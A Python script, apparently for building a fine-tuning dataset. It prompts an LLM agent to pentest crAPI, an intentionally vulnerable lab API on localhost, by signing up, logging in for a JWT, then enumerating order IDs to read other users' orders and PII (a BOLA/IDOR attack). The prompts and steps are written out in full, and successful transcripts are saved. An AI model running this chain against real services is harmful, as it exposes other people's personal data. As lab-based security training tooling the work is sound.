# -*- coding: utf-8 -*-
"""
CHAIN SEEDER crAPI v2 — "SEBAB-AKIBAT" (causal). Variasi target chaining kedua buat dataset besar.
Pola sama agentic_chain_v2.py: SYSTEM kausal (reason backward) + jalur GAGAL->SADAR (test_idor tanpa
token -> gagal/no-leak -> sadar butuh JWT -> signup->login->ulang) + variasi email/number.
Terima HANYA kalau broken_object_auth_confirmed:true. Token dinormalisasi -> $TOKEN.
Jalan:
  ~/llama-ft-env/bin/python -I ~/agentic_chain_crapi_v2.py --out ~/transcripts_chain_crapi_v2.jsonl --episodes 1000 --concurrency 24
"""
import argparse, json, re, random, copy
from concurrent.futures import ThreadPoolExecutor
import sys
sys.path.insert(0, "/home/ubuntu")
import agentic_selfplay_vllm as A

CRAPI = "http://localhost:8888"
ORDERS = CRAPI + "/workshop/api/shop/orders/1"
MAX_STEPS = 8

SYSTEM_CHAIN = (
    "You are an autonomous API pentester on an AUTHORIZED lab (crAPI). The goal is BOLA: read OTHER users' "
    "order objects (their emails/PII). The key skill is CAUSAL REASONING: reason BACKWARD from the goal.\n\n"
    "CAUSAL CHAIN: to read another user's orders through the authenticated endpoint you must present a valid JWT -> "
    "a JWT comes from LOGIN -> login needs an ACCOUNT -> so you must SIGNUP first. "
    "Order: signup -> login (grab JWT) -> test_idor with that JWT. If you skip auth you get nothing useful — "
    "that failure TELLS you a token is required.\n\n"
    'Each turn output EXACTLY ONE JSON object; in "thought" state WHY this step is needed (the causal link).\n'
    '  {"thought":"I need a JWT to be recognized, and a JWT comes from login, so I signup first","tool":"http","args":{"url":"...","method":"POST","json":{...}}}\n'
    '  {"thought":"now I have a JWT, use it to reach other users orders","tool":"test_idor","args":{"url":"...","id_values":[1,2,3,4,5],"token":"$TOKEN"}}\n'
    'Conclude: {"thought":"...","done":true,"verdict":"vulnerable","vuln_class":"broken_object_auth",'
    '"evidence":"<exact line broken_object_auth_confirmed:true>","analysis":"explain the causal chain: why each step enabled the next"}\n\n'
    "test_idor returns broken_object_auth_confirmed=true when, using YOUR JWT, other users' orders leak emails/PII. "
    "Carry the token with the literal $TOKEN (harness fills your real JWT)."
)

def _goal_signup(email, number):
    return ("STEP: You cannot be recognized without an account. SIGNUP first — WHY: login (next) needs existing credentials. "
            "http POST %s/identity/api/auth/signup json {\"name\":\"Hunter X\",\"email\":\"%s\",\"number\":\"%s\",\"password\":\"Test1234!\"}." % (CRAPI, email, number))

def _goal_login(email):
    return ("STEP: You have an account but no JWT, so the server treats you as anonymous. "
            "WHY: the BOLA request must carry a JWT. http POST %s/identity/api/auth/login json {\"email\":\"%s\",\"password\":\"Test1234!\"}. Read 'token'." % (CRAPI, email))

def _goal_attack():
    return ("STEP: Now you HAVE a JWT (proof of identity). USE it to read OTHER users' orders — something an anonymous "
            "caller can't. WHY it proves the bug: the server should scope orders to you, but if your JWT reads others' "
            "orders it is broken object-level auth. test_idor url=\"%s\" id_values=[1,2,3,4,5] token=\"$TOKEN\"." % ORDERS)

def _goal_premature():
    return ("STEP: Try test_idor RIGHT NOW without a token. test_idor url=\"%s\" id_values=[1,2,3,4,5] (no token yet — just try)." % ORDERS)

def _norm(x):
    if isinstance(x, str):
        return re.sub(r"eyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{4,}", "$TOKEN", x)
    if isinstance(x, dict): return {k: _norm(v) for k, v in x.items()}
    if isinstance(x, list): return [_norm(v) for v in x]
    return x

def _has_bola(result):
    return ('"broken_object_auth_confirmed": true' in result or '"broken_object_auth_confirmed":true' in result)

def run_chain(idx):
    rn = random.randint(100000, 999999)
    email = "hx%d@test.com" % rn
    number = "9" + str(random.randint(100000000, 999999999))
    causal_fail = (random.random() < 0.40)
    messages = [{"role": "system", "content": SYSTEM_CHAIN},
                {"role": "user", "content": "Target API: %s\nReason backward from the goal. %s\nOne JSON object." % (
                    CRAPI, _goal_premature() if causal_fail else _goal_signup(email, number))}]
    history = []; last_token = None
    phase = ("premature" if causal_fail else "signup")

    for turn in range(1, MAX_STEPS + 1):
        try:
            raw = A.vllm_chat(messages, max_tokens=420, temperature=0.6)
        except Exception as e:
            history.append({"step": turn, "error": str(e)}); break
        obj = A.extract_json(raw)
        if not obj:
            try: obj = A.extract_json(A.vllm_chat(messages, max_tokens=600, temperature=0.0))
            except Exception: pass
        if not obj: break
        if obj.get("done"):
            history.append({"step": turn, "model": obj, "final": True}); break
        tname = obj.get("tool")
        if tname not in ("http", "test_idor"):
            messages.append({"role": "assistant", "content": json.dumps(obj)})
            messages.append({"role": "user", "content": "Use http (signup/login) or test_idor (BOLA). One JSON object."})
            continue
        targs = obj.get("args", {}) or {}
        if tname == "test_idor" and last_token and not targs.get("token"):
            targs["token"] = last_token
        result = A.TOOLS[tname](targs)

        obj_store = copy.deepcopy(obj); obj_store["args"] = _norm(obj_store.get("args", {}))
        history.append({"step": turn, "model": obj_store, "tool": tname,
                        "args": _norm(copy.deepcopy(targs)), "result": result[:1200]})
        messages.append({"role": "assistant", "content": json.dumps(obj)})
        m = re.search(r"eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+", result)
        if m: last_token = m.group(0)

        if _has_bola(result):
            messages.append({"role": "user", "content": (
                "TOOL RESULT:\n%s\n\n[CONFIRMED] broken_object_auth_confirmed=true — chain worked. CONCLUDE: "
                "verdict=vulnerable, vuln_class=broken_object_auth, evidence=this line, analysis=explain the causal "
                "chain (signup->account, login->JWT, JWT->read others' orders). One JSON object." % result[:900])})
            try:
                fo = A.extract_json(A.vllm_chat(messages, max_tokens=600, temperature=0.0))
                if fo: history.append({"step": turn + 1, "model": fo, "final": True})
            except Exception: pass
            break

        # transisi berbasis akibat
        if phase == "premature":
            phase = "signup"
            messages.append({"role": "user", "content": (
                "TOOL RESULT:\n%s\n\n[CAUSE->EFFECT] No other users' data leaked — because you sent NO token, so the "
                "server didn't recognize you. LESSON: you must authenticate FIRST. Reason backward: BOLA needs a JWT -> "
                "JWT needs login -> login needs account. %s One JSON object." % (result[:800], _goal_signup(email, number)))})
            continue
        if phase == "signup":
            phase = "login"
            messages.append({"role": "user", "content": "TOOL RESULT:\n%s\n\n%s One JSON object." % (result[:800], _goal_login(email))})
            continue
        if phase == "login":
            phase = "attack"
            if last_token:
                messages.append({"role": "user", "content": "TOOL RESULT:\n%s\n\n%s One JSON object." % (result[:800], _goal_attack())})
            else:
                messages.append({"role": "user", "content": "TOOL RESULT:\n%s\n\nNo JWT captured — login again and read 'token'. %s One JSON object." % (result[:800], _goal_login(email))})
            continue
        messages.append({"role": "user", "content": "TOOL RESULT:\n%s\n\n%s One JSON object." % (result[:800], _goal_attack())})
    else:
        messages.append({"role": "user", "content": "Conclude now based ONLY on tool outputs. One JSON object."})
        try:
            fobj = A.extract_json(A.vllm_chat(messages, max_tokens=600, temperature=0.0))
            if fobj: history.append({"step": MAX_STEPS + 1, "model": fobj, "final": True, "forced": True})
        except Exception: pass

    is_chain, chain_ev = A._detect_chain(history)
    confirmed = any(_has_bola(str(h.get("result", ""))) for h in history)
    return {"episode": idx, "target": ORDERS, "chain_confirmed": is_chain or confirmed,
            "chain_evidence": chain_ev, "bola_confirmed": confirmed, "causal_fail_path": causal_fail,
            "distinct_flags": sorted(set(f for h in history for f in A._flags_in(str(h.get("result", ""))))),
            "multi_bug": True, "transcript": history}

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", required=True)
    ap.add_argument("--episodes", type=int, default=1000)
    ap.add_argument("--concurrency", type=int, default=24)
    args = ap.parse_args()
    for _ in range(60):
        try:
            A.SESSION.get("http://127.0.0.1:8000/v1/models", timeout=5).raise_for_status(); break
        except Exception:
            import time; time.sleep(5)
    print("[chain-crapi-v2] mulai episodes=%d concurrency=%d" % (args.episodes, args.concurrency), flush=True)
    done = ok = okfail = 0
    with ThreadPoolExecutor(max_workers=args.concurrency) as ex:
        futs = [ex.submit(run_chain, i) for i in range(args.episodes)]
        with open(args.out, "w", encoding="utf-8") as fo:
            for fut in futs:
                r = fut.result(); done += 1
                if r.get("bola_confirmed"):
                    ok += 1
                    if r.get("causal_fail_path"): okfail += 1
                fo.write(json.dumps(r, ensure_ascii=False) + "\n")
                if done % 20 == 0:
                    print("  done=%d/%d chain_sukses=%d (via gagal->sadar=%d)" % (done, args.episodes, ok, okfail), flush=True)
    print("[chain-crapi-v2] DONE. episodes=%d chain_sukses=%d (causal-fail sukses=%d) -> %s" % (args.episodes, ok, okfail, args.out), flush=True)

if __name__ == "__main__":
    main()
